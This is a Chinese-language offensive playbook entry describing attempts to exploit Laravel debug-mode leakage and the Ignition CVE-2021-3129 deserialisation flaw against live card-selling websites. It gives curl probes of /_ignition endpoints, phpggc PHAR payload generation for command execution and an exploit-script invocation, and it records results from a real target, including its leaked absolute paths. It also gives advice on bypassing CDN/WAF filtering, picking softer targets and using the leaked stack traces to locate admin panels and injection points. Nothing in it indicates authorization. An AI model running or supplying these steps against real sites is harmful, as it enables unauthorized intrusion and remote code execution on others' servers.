# Laravel APP_DEBUG 泄露 + Ignition 暴露面（CVE-2021-3129 触发到 PHAR、反序列化失败）

## 与已有条目的差异（先看，避免重复投入）
- **#564**：Laravel 生产 debug 未关的一般探查手法（首页/接口 500 抽表名、路径）。本条复用它，但补充了同一目标上「Ignition health-check + phpggc PHAR 链」的实测断点结论。
- **#566**：另一发卡站（不同 IP、部署 /dujiaoka 前缀、acg-faka 变体），3129 同样未打通。本条是**不同目标不同部署**（/www/wwwroot/site/ /api/user），现象更明确：日志清除 + PHAR 转换成功、phar:// 明确报 Deserialisation failed，可与 #566 交叉印证「该漏洞面在这些发卡站上普遍被补丁堵死」。

## 前置条件
- 目标为 Laravel 应用，生产 APP_DEBUG=true（异常即渲染 Ignition/Whoops 全栈页）。
- 目标可直连，无需任何账号（--noproxy / requests trust_env=False, verify=False 绕过本地代理与证书校验）。
- 本地工具：php-cli（本例 8.4）+ phpggc + ambionics laravel-ignition-command-execution validation.py。

## 步骤与判据

### 1) 匿名 500 确认 APP_DEBUG 开启（信息泄露本身成立）
```bash
curl -sk -D - -o /tmp/u.html https://<TARGET>/api/user
wc -c /tmp/u.html
grep -oE '(in file /[^ ]+\.php on line [0-9]+|#[0-9]+ /[^ ]+\.php\([0-9]+\)|laravel_version[^<]{0,20}|php[^<]{0,12}7\.4)' /tmp/u.html | sort -u
grep -oE 'RouteNotFoundException|Route \[[^]]+\] not defined' /tmp/u.html | head
```
判据：HTTP 500 + 响应体含 `in file /.../vendor/laravel/framework/...on line N`、`#0 /...` 调用栈、`laravel_version=6.20.42`、`php=7.4.33`、绝对路径 `/www/wwwroot/site/`。实测：500 / 561696B，泄露 `/www/wwwroot/site/` 全栈。
常见入口：`/api/user` 这类未定义 auth 中间件的路由在匿名访问时抛 `Route [login] not defined` → 500 全栈页，比首页更稳（首页可能 200）。

### 2) 确认 Ignition 命令执行面（CVE-2021-3129 前置）
```bash
curl -sk https://<TARGET>/_ignition/health-check
# 期望: 200 {"can_execute_commands":true}
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -X POST https://<TARGET>/_ignition/execute-solution \
 -H 'Content-Type: application/json' -d '{"solution":"X","parameters":{}}'
# 期望非 404（路由存在）
```

### 3) 尝试 3129 反序列化 RCE（本例到此失败）
```bash
phpggc --phar phar -f -o exp_id.phar monolog/rce1 system id # 或 laravel/rce 系列
python3 laravel-ignition-command-execution.py https://<TARGET> exp_id.phar /www/wwwroot/site/
```
实测断点（关键结论）：
- `+ Logs cleared`（MakeViewVariableOptionalSolution 写日志成功）→ 日志路径正确、日志写入面通。
- `+ Successfully converted to PHAR !` → payload 成功转成 PHAR 落盘/触发。
- phar:// 触发步：monolog/command execution validation1 与 laravel/command execution validation9 **均返回 "Deserialisation failed"**（非 500），**未取得命令执行**。

## 失败原因与判读
1. `Deserialisation failed` 而日志清除/PHAR 转换都成功 → 目标一端 phar 反序列化被拦，最常见是该 Laravel/Ignition 版本已带 `isSafePath` 等修复补丁，或目标 PHP 反序列化限制（phpggc chain 与运行 PHP 版本/gadget 不匹配）。换 gadget 链成本高、收益低，**换目标或先确认补丁状态再投入**。
2. 若 health-check 返回 false 或 execute-solution 404 → 该版本无此面（Laravel ≥8.4.2 已修 3129），立即收手。
3. 若 500 页只剩通用 "Server Error" 无 Illuminate/无堆栈 → debug 已关，本条不成立。
4. 走 CDN/WAF 时可能改写含 SQL 的响应体 → 加 `-H 'Accept: text/html'` 或用 `--resolve` 直连源站。

## 价值与后续
即使 3129 不通，第 1 步的 561KB 全栈页本身就是 medium 级信息泄露：给出框架/PHP 版本、docroot 绝对路径、路由到控制器的强类型签名与完整业务栈，可直接供后续猜路由、定位后台、判断注入面，也证明生产 debug 未关需修。

## 证据落盘（本次）
- /opt/artex…/（500 页原 body、health-check 响应、exp 输出）
